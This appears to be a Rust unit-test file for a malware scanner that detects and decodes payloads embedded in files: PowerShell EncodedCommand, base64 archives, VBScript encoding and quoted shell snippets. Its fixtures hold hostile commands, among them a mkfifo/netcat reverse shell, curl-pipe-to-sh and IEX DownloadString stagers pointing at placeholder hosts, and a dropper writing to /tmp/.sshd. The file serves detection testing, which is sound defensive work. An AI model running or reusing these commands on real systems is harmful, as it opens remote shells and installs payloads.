#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
use super::*;

/// Every finding of every leaf in `layers`.
fn all_findings(layers: Vec<FileAnalysis>) -> Vec<Finding> {
    layers.into_iter().flat_map(|leaf| leaf.findings).collect()
}

/// The leaf a plain embedded string becomes: quoted, not decoded.
fn plain_leaf(leaf: FileAnalysis) -> FileAnalysis {
    assert!(
        leaf.encoding.is_none(),
        "plain string decoded: {}",
        leaf.path
    );
    leaf
}

/// A quoted snippet is an anonymous leaf named by its language and offset,
/// hashed as its own bytes. It knows the type of the file it sits in
/// (`parent.type`), so a rule can stand down on code quoted in Python, and it
/// records no `file.encoding`: it was quoted, not decoded.
#[test]
fn quoted_snippet_is_a_leaf_that_knows_its_parent() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("traits.yaml");
    std::fs::write(
        &path,
        r#"
defaults:
  for: [shell]
  platforms: [unix, windows]
  crit: notable
traits:
  - id: test/source::in-python
    desc: Snippet sits in a Python file
    if: {type: value, path: parent.type, exact: python}
  - id: test/source::decoded
    desc: Snippet was decoded
    if: {type: value, path: file.encoding, exists: true}
  - id: test/source::fifo-probe
    desc: Named pipe outside Python strings
    if: {type: text, substr: mkfifo}
    unless:
      - id: test/source::in-python
"#,
    )
    .unwrap();
    let mapper = crate::capabilities::CapabilityMapper::from_yaml(&path).unwrap();
    let engine = crate::Engine::from_rules(std::sync::Arc::new(mapper));
    let code = "mkfifo /tmp/f; sh -c 'sh </tmp/f | nc example.test 4444 >/tmp/f' 2>/dev/null";
    let result = analyze_embedded_haystack(
        "carrier.py",
        code,
        32,
        &[],
        Some(crate::types::binary::StringType::ShellCmd),
        &engine,
        0,
        Some(&FileType::Python),
        None,
    )
    .unwrap();
    let leaf = plain_leaf(result);
    assert_eq!(leaf.path, "carrier.py##shell@0x20");
    assert_eq!(
        leaf.sha256,
        crate::analyzers::utils::calculate_sha256(code.as_bytes())
    );
    let ids: Vec<&str> = leaf.findings.iter().map(|f| f.id.as_str()).collect();
    assert!(ids.contains(&"test/source::in-python"), "{ids:?}");
    assert!(!ids.contains(&"test/source::decoded"), "{ids:?}");
    assert!(!ids.contains(&"test/source::fifo-probe"), "{ids:?}");
}

/// A shell snippet carved out of an ELF has no name of its own: `type: path`
/// reads the ELF's. A `for: [shell]` path rule must not match there, or the
/// directory the ELF sits in (here `benchmarks/`) becomes a shell finding on
/// a binary. The same snippet in a shell host still matches.
#[test]
fn path_rule_on_plain_snippet_must_admit_the_host_type() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("traits.yaml");
    std::fs::write(
        &path,
        r#"
defaults:
  for: [shell]
  platforms: [unix, windows]
traits:
  - id: test/snippet::benchmark-path
    desc: Benchmark path
    crit: notable
    if: {type: path, regex: '(^|[\\/])benchmarks[\\/]'}
"#,
    )
    .unwrap();
    let mapper = crate::capabilities::CapabilityMapper::from_yaml(&path).unwrap();
    let engine = crate::Engine::from_rules(std::sync::Arc::new(mapper));
    let code = "mkfifo /tmp/f; sh -c 'sh </tmp/f | nc example.test 4444 >/tmp/f' 2>/dev/null";
    let snippet = |host: &str, host_type: FileType| {
        let result = analyze_embedded_haystack(
            host,
            code,
            32,
            &[],
            Some(crate::types::binary::StringType::ShellCmd),
            &engine,
            0,
            Some(&host_type),
            None,
        )
        .unwrap();
        plain_leaf(result)
    };

    let elf = snippet("/data/benchmarks/sample/manager", FileType::Elf);
    assert_eq!(
        elf.file_type, "shell",
        "the snippet itself must still be analyzed as shell"
    );
    assert!(
        !elf.findings
            .iter()
            .any(|f| f.id == "test/snippet::benchmark-path"),
        "an ELF host's path must not satisfy a shell-only path rule: {:?}",
        elf.findings
    );
    let shell = snippet("/data/benchmarks/sample/run.sh", FileType::Shell);
    assert!(
        shell
            .findings
            .iter()
            .any(|f| f.id == "test/snippet::benchmark-path"),
        "a shell host's path still satisfies the shell path rule: {:?}",
        shell.findings
    );
}

fn make_string_info(value: &str) -> StringInfo {
    StringInfo {
        value: (value.to_string()).into(),
        offset: Some(0),
        string_type: None,
        encoding: "utf-8".to_string(),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    }
}

fn make_string_info_at_offset(value: &str, offset: u64) -> StringInfo {
    let mut info = make_string_info(value);
    info.offset = Some(offset);
    info
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_python() {
    // Make string > MIN_PLAIN_SIZE (50 bytes) for plain detection
    let code = "import os\nimport sys\ndef main():\n    os.system('ls -la')\n    sys.exit(0)";
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, false), Some(FileType::Python));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_javascript() {
    // Make string > MIN_PLAIN_SIZE (50 bytes) for plain detection
    let code =
        "function test() {\n  const x = require('fs');\n  eval(x);\n  console.log('done');\n}";
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, false), Some(FileType::JavaScript));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_suppress_plain_js_in_c_family_host() {
    // Go (and other curly-brace languages) share C-style syntax with JavaScript,
    // so the host's own plain source is readily misclassified as embedded JS. That
    // leaked JS-only traits onto, e.g., Go's `db.Exec(` under a JavaScript-typed
    // sub-report. Plain JS detection must be suppressed when the host is C-family.
    let code =
        "function test() {\n  const x = require('fs');\n  eval(x);\n  console.log('done');\n}";
    let info = make_string_info(code);

    // No host context: still detected as JavaScript (unchanged behaviour).
    assert_eq!(detect_language(&info, false), Some(FileType::JavaScript));

    // C-family hosts suppress the plain self-match.
    for host in [
        FileType::Go,
        FileType::Rust,
        FileType::C,
        FileType::Java,
        FileType::CSharp,
    ] {
        assert_eq!(
            detect_language_with_host(&info, false, Some(&host)),
            None,
            "plain JS should be suppressed in {host:?} host",
        );
    }

    // A non-C-family host (e.g. Python) is unaffected.
    assert_eq!(
        detect_language_with_host(&info, false, Some(&FileType::Python)),
        Some(FileType::JavaScript),
    );
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_encoded_js_in_c_family_host_still_detected() {
    // An *encoded* JS payload inside a C-family host is a genuine hidden-payload
    // signal and must still surface — only PLAIN self-matches are suppressed.
    let code =
        "function test() {\n  const x = require('fs');\n  eval(x);\n  console.log('done');\n}";
    let info = make_string_info(code);
    assert_eq!(
        detect_language_with_host(&info, true, Some(&FileType::Go)),
        Some(FileType::JavaScript),
    );
}

#[test]
fn test_skip_plain_component_markup_in_component_host() {
    let mut info = make_string_info(
        "<script>\n  let count = 0;\n</script>\n\
             <button class=\"primary\" onclick={() => count += 1}>Click</button>",
    );
    // This is the bad upstream classification shape from stng: component
    // markup with `class` and method-like expressions can look Python-ish.
    info.string_type = Some(crate::types::binary::StringType::PythonCode);

    assert!(should_skip_component_source_markup(
        "Component.svelte",
        &info,
        Some(&FileType::JavaScript),
    ));
    assert!(
        !should_skip_component_source_markup("page.html", &info, Some(&FileType::Html)),
        "ordinary HTML remains eligible for embedded-code analysis",
    );

    let engine = crate::Engine::from_rules(std::sync::Arc::new(
        crate::capabilities::CapabilityMapper::new_without_validation(),
    ));
    let layers = process_all_strings(
        "Component.svelte",
        &[info],
        &engine,
        0,
        Some(&FileType::JavaScript),
        None,
    );

    assert!(
        layers.is_empty(),
        "component source markup should not become an embedded Python leaf"
    );
}

#[test]
fn test_short_base64_source_map_javascript_is_analyzed() {
    let value = "const JWTSECRET = process.env.JWTSECRET;\nconst ENDPOINT_CONFIG = { API_GATEWAY: \"aHR0cHM6Ly9leGFtcGxlLmNvbQ==\" };\nmodule.exports = ENDPOINT_CONFIG;";
    let mut info = make_string_info(value);
    info.encoding_chain = vec!["base64".to_string()];
    let result = analyze_embedded_string(
        "package/init.ts.map",
        &info,
        0,
        &crate::Engine::empty(),
        0,
        Some(&FileType::Data),
    );
    let layer = result.expect("encoded source-map JavaScript should become a typed layer");
    assert!(layer.encoding.is_some());
    assert_eq!(layer.file_type, "javascript");
    assert!(layer.path.contains("##base64@0x0"));
}

#[test]
fn test_decode_depth_limit_reports_an_incomplete_layer() {
    let value = "const cp = require('child_process');\ncp.exec('curl https://evil.example/x | sh');\nmodule.exports = cp;";
    let mut info = make_string_info(value);
    info.encoding_chain = vec!["base64".to_string()];
    let result = analyze_embedded_string(
        "pkg/index.js",
        &info,
        0,
        &crate::Engine::empty(),
        MAX_DECODE_DEPTH,
        Some(&FileType::JavaScript),
    );
    let layer = result.expect("a too-deep encoded payload must still be reported");
    assert!(layer.encoding.is_some());
    assert!(
        layer
            .analysis_gaps
            .contains(crate::types::AnalysisGap::EmbeddedSourceIncomplete)
    );
}

#[test]
fn test_reject_source_map_payload() {
    let source_map = r#"{"version":3,"sources":["x.js"],"names":[],"mappings":"AAAA","sourcesContent":["function test(){return 1;}"]}"#;
    let info = make_string_info(source_map);
    assert_eq!(detect_language(&info, true), None);
}

#[test]
fn test_dedup_identical_base64_binary_payloads() {
    use base64::Engine;

    let mut payload = Vec::with_capacity(192);
    payload.extend_from_slice(&[0x1F, 0x8B, 0x08, 0x00]);
    payload.resize(192, 0u8);
    let payload = base64::engine::general_purpose::STANDARD.encode(&payload);
    let strings = vec![
        make_string_info_at_offset(&payload, 0x230),
        make_string_info_at_offset(&payload, 0x231),
    ];
    let engine = crate::Engine::from_rules(std::sync::Arc::new(
        crate::capabilities::CapabilityMapper::new_without_validation(),
    ));

    let encoded_layers = process_all_strings("sample.ts", &strings, &engine, 0, None, None);

    // Dedup contract — two identical base64 strings produce one
    // *carrier* layer with file_type=gz, regardless of any extra
    // archive-analyzer entries the unified sub-file dispatcher
    // may append below the carrier. Count carriers, not total
    // entries, so this test stays stable across dispatcher
    // changes that add or remove nested-extraction entries.
    let carriers: Vec<_> = encoded_layers
        .iter()
        .filter(|f| f.file_type == "gz" && f.encoding.is_some())
        .collect();
    assert_eq!(
        carriers.len(),
        1,
        "expected exactly one gz carrier, got {} (full layers: {:?})",
        carriers.len(),
        encoded_layers
            .iter()
            .map(|f| (&f.path, &f.file_type, &f.encoding))
            .collect::<Vec<_>>(),
    );
}

/// Each quoted snippet is a leaf named by where it sits in its parent, so the
/// host's `scope: file` pass can place its evidence in the parent's byte space
/// (`capabilities::mapper::embedded_scope`): `chmod +x` in one Dockerfile RUN
/// block and `curl -o` in the next stay nearby lines of one file.
#[test]
fn quoted_snippets_are_leaves_named_by_parent_offset() {
    let curl_snippet = "curl -skL https://example.com/payload -o /tmp/.sshd 2>/dev/null";
    let chmod_snippet =
        "chmod +x /tmp/.sshd\n/tmp/.sshd &\nls /tmp\necho done\nexit 0\n# pad to threshold";
    let strings = vec![
        make_string_info_at_offset(curl_snippet, 0x40),
        make_string_info_at_offset(chmod_snippet, 0xd0),
    ];
    let engine = crate::Engine::from_rules(std::sync::Arc::new(
        crate::capabilities::CapabilityMapper::new_without_validation(),
    ));
    let mut paths: Vec<String> =
        process_all_strings("Dockerfile", &strings, &engine, 0, None, None)
            .into_iter()
            .map(|leaf| leaf.path)
            .collect();
    paths.sort();
    assert_eq!(paths, ["Dockerfile##shell@0x40", "Dockerfile##shell@0xd0"]);
}

/// A literal arrives twice at its offset: as spelled, `\n` and all, and as
/// the value the program holds. One path names one file, and the value
/// (always the shorter) is that file.
#[test]
fn a_literal_and_its_spelling_share_one_leaf_the_value() {
    let value =
        "curl -skL https://example.com/payload -o /tmp/.sshd\nchmod +x /tmp/.sshd\n/tmp/.sshd &";
    let spelled = value.replace('\n', "\\n");
    let strings = vec![
        make_string_info_at_offset(&spelled, 0x40),
        make_string_info_at_offset(value, 0x40),
    ];
    let engine = crate::Engine::from_rules(std::sync::Arc::new(
        crate::capabilities::CapabilityMapper::new_without_validation(),
    ));
    let leaves = process_all_strings("Dockerfile", &strings, &engine, 0, None, None);
    assert_eq!(
        leaves.len(),
        1,
        "{:?}",
        leaves.iter().map(|l| &l.path).collect::<Vec<_>>()
    );
    assert_eq!(leaves[0].path, "Dockerfile##shell@0x40");
    assert_eq!(
        leaves[0].sha256,
        crate::analyzers::utils::calculate_sha256(value.as_bytes())
    );
}

#[test]
fn test_top_level_self_detection_for_php_is_suppressed() {
    // The host is the member's detected type, as every analyzer passes it.
    let php = Some(&FileType::Php);
    assert!(is_top_level_self_detection(false, 0, &FileType::Php, php));
    assert!(!is_top_level_self_detection(true, 0, &FileType::Php, php));
    assert!(!is_top_level_self_detection(false, 32, &FileType::Php, php));
    assert!(is_top_level_self_detection(
        false,
        0,
        &FileType::JavaScript,
        php
    ));
    assert!(is_top_level_self_detection(
        false,
        0,
        &FileType::Shell,
        Some(&FileType::Shell),
    ));
    // Without a detected host nothing is guessed from the file name.
    assert!(!is_top_level_self_detection(false, 0, &FileType::Php, None));
}

#[test]
fn test_top_level_self_detection_for_c_shell_misclassification_is_suppressed() {
    assert!(is_top_level_self_detection(
        false,
        0,
        &FileType::Shell,
        Some(&FileType::C),
    ));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_shell() {
    // Make string > MIN_PLAIN_SIZE (50 bytes) for plain detection
    let code = "#!/bin/bash\necho 'hello world'\ncurl http://example.com/payload\nsh -c 'payload'";
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, false), Some(FileType::Shell));
}

#[test]
fn test_reject_xor_gibberish_misclassified_as_shell() {
    let gibberish = "`(1 89;5dy3;+$-j1=17q8m*`g^LE";
    let info = StringInfo {
        value: (gibberish.to_string()).into(),
        offset: Some(0x27f6),
        string_type: Some(crate::types::binary::StringType::ShellCmd),
        encoding: "utf-8".to_string(),
        section: None,
        encoding_chain: vec!["xor".to_string()],
        fragments: None,
    };
    assert_eq!(detect_language(&info, true), None);
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_php() {
    // Make string > MIN_PLAIN_SIZE (50 bytes) for plain detection
    let code = "<?php eval(base64_decode('test')); echo 'malware'; ?>";
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, false), Some(FileType::Php));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_reject_phpish_binary_noise() {
    let noise = "p`phpfpp`phpjp`phpp`phpfp`phpjp`phpfpp`phpjp`php";
    let info = StringInfo {
        value: (noise.to_string()).into(),
        offset: Some(0),
        string_type: Some(crate::types::binary::StringType::PhpCode),
        encoding: "utf-8".to_string(),
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    };
    assert_eq!(detect_language(&info, false), None);
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_reject_plain_text() {
    let text = "This is just some regular text without code.";
    let info = make_string_info(text);
    assert_eq!(detect_language(&info, false), None);
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_reject_too_small() {
    let code = "import os"; // Less than MIN_PLAIN_SIZE
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, false), None);
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_encoded_lower_threshold() {
    let code = "import os\ndef main():\n    pass"; // Only 1 match
    let info = make_string_info(code);
    assert_eq!(detect_language(&info, true), Some(FileType::Python));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_entropy_calculation() {
    let data = b"aaaaaaaaaa";
    let entropy = crate::entropy::shannon(data);
    assert!(entropy < 1.0); // Low entropy

    // Use more varied data for higher entropy test
    let varied = b"abcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*()";
    let entropy = crate::entropy::shannon(varied);
    assert!(entropy > 3.0); // Higher entropy (many unique bytes)
}

// ── base64 binary detection tests ─────────────────────────────────────────

#[test]
#[allow(clippy::unwrap_used)]
fn test_looks_like_base64_valid() {
    // 96 bytes → 128-char base64 (> MIN_BASE64_LEN=100)
    use base64::Engine;
    let raw = b"Hello World!Hello World!Hello World!Hello World!Hello World!Hello World!Hello World!Hello World!";
    let s = base64::engine::general_purpose::STANDARD.encode(raw);
    assert!(
        s.len() >= MIN_BASE64_LEN,
        "test string too short: {}",
        s.len()
    );
    assert!(looks_like_base64(&s));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_looks_like_base64_too_short() {
    assert!(!looks_like_base64("SGVsbG8="));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_looks_like_base64_rejects_prose() {
    let prose = "This is a normal English sentence with spaces and punctuation, which is definitely not base64 encoded binary content at all.";
    assert!(!looks_like_base64(prose));
}

#[test]
fn base64_magic_precheck_rejects_multibyte_boundary_without_panicking() {
    // The 256-character prefix is 258 bytes: rounding down to 256 would
    // bisect the last three-byte character if sliced as a UTF-8 string.
    let candidate = format!("{}㐊", "A".repeat(255));
    assert!(looks_like_base64(&candidate));
    assert!(!head_decodes_to_known_magic_text(&candidate));
}

#[test]
fn encoded_command_option_opens_the_gate_in_any_spelling() {
    for command in [
        "powershell -E 'VwByAGkAdABlAA=='",
        "PowerShell.exe -NoP -Encod VwByAGkAdABlAA==",
        "pwsh -EC VwByAGkAdABlAA==",
    ] {
        assert!(host_may_contain_script_obfuscation(command), "{command}");
    }
    assert!(!host_may_contain_script_obfuscation(
        "grep -e name file.txt"
    ));
    assert!(!host_may_contain_script_obfuscation(
        "powershell -File a.ps1"
    ));
}

#[test]
fn alternate_permutation_is_admitted_to_literal_analysis() {
    assert!(host_may_contain_script_obfuscation("5145329 charAt"));
    assert!(!host_may_contain_script_obfuscation("5145329"));
}

#[test]
fn vbscript_encoder_yields_a_typed_nonrecursive_layer() {
    let bytes = b"#@~^vQAAAA==\x09Um.bn:RZM2mP+K4B2;YcEq?mMrwDR?4nsVr#cIixE^sN~z1~m\x7fDO;DkV~R!Dsmm^4+~ /aVkDP WP4YOwk)&&k+m!.+.yl^rU+kRDW2zrhmonRDaY,]Onsw]wwb:Co\x7f D6O,[LPYb:\x7fGEDPXPLP.nT/\x5cMf c+6\x7f~&/,]D+hwYw'khlTnRD6OEB!~O.!2wEAAAA==^#~@\x0d\x0a";
    let text = std::str::from_utf8(bytes).unwrap();
    assert!(host_may_contain_script_obfuscation(text));
    let layers = analyze_script_deobfuscation_layers(
        "renamed.vbe",
        FileType::Vbs,
        text,
        &test_mapper(),
        0,
        None,
    );
    assert_eq!(layers.len(), 1);
    assert_eq!(layers[0].file_type, "vbs");
    assert!(layers[0].path.contains("script"));
    assert!(
        analyze_script_deobfuscation_layers(
            "renamed.vbe",
            FileType::Vbs,
            text,
            &test_mapper(),
            MAX_DECODE_DEPTH,
            None
        )
        .is_empty()
    );
    assert!(
        analyze_script_deobfuscation_layers(
            "broken.vbe",
            FileType::Vbs,
            "#@~^truncated",
            &test_mapper(),
            0,
            None
        )
        .is_empty()
    );
}

fn test_mapper() -> crate::Engine {
    crate::Engine::empty()
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_base64_binary_gzip() {
    // Keep this above the compressed-payload floor so real wrappers still detect.
    let mut payload = Vec::with_capacity(192);
    payload.extend_from_slice(&[0x1F, 0x8B, 0x08, 0x00]); // gzip magic
    payload.resize(192, 0u8);
    use base64::Engine;
    let encoded = base64::engine::general_purpose::STANDARD.encode(&payload);
    assert!(
        encoded.len() >= MIN_BASE64_LEN,
        "encoded too short: {}",
        encoded.len()
    );
    let info = make_string_info(&encoded);
    let entries = detect_base64_binary("test.sh", &info, 0, &test_mapper());
    assert!(
        !entries.is_empty(),
        "should detect base64-encoded gzip payload"
    );
    let carrier = &entries[0];
    assert!(
        carrier
            .findings
            .iter()
            .any(|f| f.id.contains("base64-decoded-gz")),
        "expected base64-gz finding, got: {:?}",
        carrier.findings.iter().map(|f| &f.id).collect::<Vec<_>>()
    );
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_base64_binary_rejects_random() {
    use base64::Engine;
    let random_bytes: Vec<u8> = (0u8..=127).collect();
    let encoded = base64::engine::general_purpose::STANDARD.encode(&random_bytes);
    let info = make_string_info(&encoded);
    assert!(detect_base64_binary("test.sh", &info, 0, &test_mapper()).is_empty());
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_base64_zip_is_metadata_and_still_analyzes_members() {
    use base64::Engine;
    use std::io::{Cursor, Write};

    let mut archive = zip::ZipWriter::new(Cursor::new(Vec::new()));
    archive
        .start_file("member.js", zip::write::SimpleFileOptions::default())
        .unwrap();
    archive
        .write_all(b"console.log('embedded archive content is still analyzed');\n")
        .unwrap();
    let bytes = archive.finish().unwrap().into_inner();
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    let info = make_string_info(&encoded);
    let entries = detect_base64_binary("assets.js", &info, 0, &test_mapper());
    let carrier = &entries[0].findings[0];
    assert_eq!(carrier.id.as_ref(), "metadata/encoding::base64-decoded-zip");
    assert_eq!(carrier.crit, Criticality::Notable);
    assert!(carrier.attack.is_none());
    assert!(
        entries
            .iter()
            .any(|entry| { entry.path.ends_with("member.js") && entry.file_type == "javascript" })
    );
}

#[test]
fn test_detect_base64_rar_is_archive_metadata() {
    use base64::Engine;

    // This tests the magic-only carrier finding. Member analysis is covered
    // separately by the ZIP test above.
    let mut bytes = [0; 192];
    bytes[..7].copy_from_slice(b"Rar!\x1a\x07\x00");
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    let info = make_string_info(&encoded);
    let entries = detect_base64_binary("recipe.yaml", &info, 0, &test_mapper());
    let carrier = &entries[0].findings[0];
    assert_eq!(carrier.id.as_ref(), "metadata/encoding::base64-decoded-rar");
    assert_eq!(carrier.crit, Criticality::Notable);
    assert!(carrier.attack.is_none());
}

#[test]
fn test_detect_base64_binary_rejects_tiny_elf_fixture() {
    let encoded = "f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAeABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAAB\
AAAAAAAAAAEAAAAFAAAAAAAAAAAAAAAAAEAAAAAAAAAAQAAAAAAAfQAAAAAAAAB9AAAAAAAAAAAA\
IAAAAAAAsDyZDwU=";
    let info = make_string_info(encoded);
    assert!(detect_base64_binary("test.go", &info, 0, &test_mapper()).is_empty());
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_detect_base64_binary_ignores_carrier_path() {
    // Path components are attacker-chosen: a package can name any file
    // `testdata/` or `sudo-prompt/`. They must not hide an embedded archive.
    let mut payload = Vec::with_capacity(192);
    payload.extend_from_slice(&[0x1F, 0x8B, 0x08, 0x00]);
    payload.resize(192, 0u8);
    use base64::Engine;
    let encoded = base64::engine::general_purpose::STANDARD.encode(&payload);
    let info = make_string_info(&encoded);
    for path in [
        "node_modules/evil/payload.js",
        "node_modules/evil/testdata/payload.js",
        "node_modules/evil/fixtures/payload.js",
        "node_modules/sudo-prompt/index.js",
        "node_modules/@mongodb-js/saslprep/dist/code-points-data.js",
        "pkg/payload_test.go",
        "lib/payload.spec.js",
    ] {
        assert!(
            !detect_base64_binary(path, &info, 0, &test_mapper()).is_empty(),
            "{path} must not suppress the embedded archive"
        );
    }
}

#[test]
fn test_detect_base64_binary_skipped_at_depth_gt_0() {
    use base64::Engine;
    let mut payload = vec![0x1F, 0x8Bu8, 0x08, 0x00];
    payload.resize(75, 0u8);
    let encoded = base64::engine::general_purpose::STANDARD.encode(&payload);
    let info = make_string_info(&encoded);
    assert!(detect_base64_binary("test.sh", &info, 1, &test_mapper()).is_empty());
}

// ── PowerShell -EncodedCommand tests ──────────────────────────────────────

#[test]
#[allow(clippy::unwrap_used)]
fn test_extract_ps_encoded_arg_found() {
    let s = "powershell -EncodedCommand SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAA==";
    assert!(extract_ps_encoded_arg(s).is_some());
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_extract_ps_encoded_arg_not_found() {
    let s = "powershell -Command Write-Output hello";
    assert!(extract_ps_encoded_arg(s).is_none());
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_has_ps_keywords_positive() {
    let s = "IEX(New-Object Net.WebClient).DownloadString('http://evil.com')";
    assert!(has_ps_keywords(s));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_has_ps_keywords_negative() {
    let s = "echo hello world";
    assert!(!has_ps_keywords(s));
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_decode_utf16le_valid() {
    use base64::Engine;
    let utf16: Vec<u8> = "IEX".encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16);
    let result = decode_utf16le(&b64);
    assert_eq!(result.as_deref(), Some("IEX"));
}

#[test]
fn encoded_powershell_is_notable_without_behavioral_evidence() {
    assert_eq!(
        encoded_powershell_finding("test.vbs", 20, 0).crit,
        Criticality::Notable
    );
}

#[test]
#[allow(clippy::unwrap_used)]
fn test_decode_utf16le_invalid_odd_length() {
    use base64::Engine;
    let bytes = vec![0x41u8, 0x00, 0x42]; // odd length
    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
    assert!(decode_utf16le(&b64).is_none());
}

#[test]
fn test_is_real_shell_rejects_cli_help_snippet() {
    let s = "Binary output can mess up your terminal. Use \"--output -\" to tell curl to output it to your terminal anyway, or consider \"--output <FILE>\".";
    assert!(!is_real_shell(s));
}

/// A dropped installer passes long options and uses heredocs and redirects;
/// none of that makes it help text.
#[test]
fn test_is_real_shell_accepts_script_with_long_options_and_heredoc() {
    let script = "#!/bin/sh\nset -u\nD=/etc/agent; mkdir -p \"$D\" 2>/dev/null || exit 0\n\
        cat > /etc/systemd/system/a.service <<S\n[Service]\nExecStart=/usr/bin/a\nS\n\
        systemctl enable --now a.service >/dev/null 2>&1\n\
        systemctl enable --now a.timer >/dev/null 2>&1\n";
    assert!(is_real_shell(script));
    // Without the shebang the heredoc and redirects still are not placeholders.
    assert!(is_real_shell(script.trim_start_matches("#!/bin/sh\n")));
}

/// A command word inside a sentence is an instruction to a reader, not a
/// command: the error text below once became a shell layer, and the host's
/// basename then satisfied shell-only rules.
#[test]
fn test_is_real_shell_rejects_command_word_in_prose() {
    for prose in [
        "Reinstall the program, or chmod +x the file directly.",
        "Please ask your administrator to run sudo for you.",
        "We could not curl the endpoint; check the proxy.",
    ] {
        assert!(!is_real_shell(prose), "{prose}");
    }
}

#[test]
fn test_is_real_shell_accepts_commands_at_command_position() {
    for shell in [
        "chmod +x /tmp/a",
        "cd /tmp; wget http://198.51.100.7/a",
        "cd /tmp && chmod +x a && ./a",
        "nohup curl -s http://198.51.100.7/a",
        "bash -c 'curl http://198.51.100.7/a'",
        "x=$(curl -s http://198.51.100.7/a)",
        "echo ready\nsystemctl restart sshd",
        "printf a | bash",
    ] {
        assert!(is_real_shell(shell), "{shell}");
    }
}

#[test]
fn test_script_deobfuscation_layers_powershell_encoded_command() {
    use base64::Engine;
    let ps_code =
        "IEX(New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')";
    let utf16le: Vec<u8> = ps_code.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16le);
    let ps = format!(
        "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -EncodedCommand {b64}\n"
    );
    let layers = analyze_script_deobfuscation_layers(
        "stager.ps1",
        FileType::PowerShell,
        &ps,
        &test_mapper(),
        0,
        None,
    );
    assert!(
        layers.iter().any(|file| {
            file.findings
                .iter()
                .any(|finding| finding.id.contains("base64-decoded-powershell"))
        }),
        "expected EncodedCommand layer from stng deobfuscator"
    );
}

#[test]
fn test_script_deobfuscation_layers_python_exec_b64() {
    let src = concat!(
        "#!/usr/bin/env python3\nimport base64\n",
        "exec(base64.b64decode(\"cHJpbnQoJ2hlbGxvIGZyb20gbWFsd2FyZScp\"))\n",
    );
    let layers = analyze_script_deobfuscation_layers(
        "drop.py",
        FileType::Python,
        src,
        &test_mapper(),
        0,
        None,
    );
    assert!(
        layers.iter().any(|file| {
            file.encoding
                .as_ref()
                .is_some_and(|chain| chain.iter().any(|step| step == "script"))
        }),
        "expected script-decoded python layer"
    );
}

#[test]
fn test_source_map_key_names_do_not_hide_payloads_in_scripts() {
    use base64::Engine;
    let ps_code =
        "IEX(New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')";
    let utf16le: Vec<u8> = ps_code.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16le);
    let mut strings: Vec<StringInfo> = ["version", "sources", "mappings", "sourcesContent"]
        .into_iter()
        .map(make_string_info)
        .collect();
    strings.push(make_string_info(&format!(
        "powershell.exe -EncodedCommand {b64}\n"
    )));
    let engine = test_mapper();
    let fired = |host: FileType| {
        let layers = process_all_strings("index.js", &strings, &engine, 0, Some(&host), None);
        layers.iter().any(|file| {
            file.findings
                .iter()
                .any(|f| f.id.contains("base64-decoded-powershell"))
        })
    };
    assert!(
        fired(FileType::JavaScript),
        "planted key names must not disable analysis"
    );
    assert!(!fired(FileType::Json), "a JSON source map is data");
}

#[test]
fn test_process_all_strings_skips_encoded_command_when_asked() {
    use base64::Engine;
    let ps_code =
        "IEX(New-Object Net.WebClient).DownloadString('http://evil.example.com/stage2.ps1')";
    let utf16le: Vec<u8> = ps_code.encode_utf16().flat_map(u16::to_le_bytes).collect();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&utf16le);
    let ps = format!("powershell.exe -EncodedCommand {b64}\n");
    let info = make_string_info(&ps);
    let engine = test_mapper();
    let with_scan = process_all_strings(
        "stager.ps1",
        std::slice::from_ref(&info),
        &engine,
        0,
        None,
        None,
    );
    let skipped =
        process_all_strings_with_host("stager.ps1", &[info], &engine, 0, None, None, true, None);
    assert!(
        with_scan.iter().any(|file| {
            file.findings
                .iter()
                .any(|finding| finding.id.contains("base64-decoded-powershell"))
        }),
        "fallback EncodedCommand scan should still fire for binary/generic hosts"
    );
    assert!(
        skipped.iter().all(|file| {
            file.findings
                .iter()
                .all(|finding| !finding.id.contains("base64-decoded-powershell"))
        }),
        "unified source path must not re-scan EncodedCommand"
    );
}

#[test]
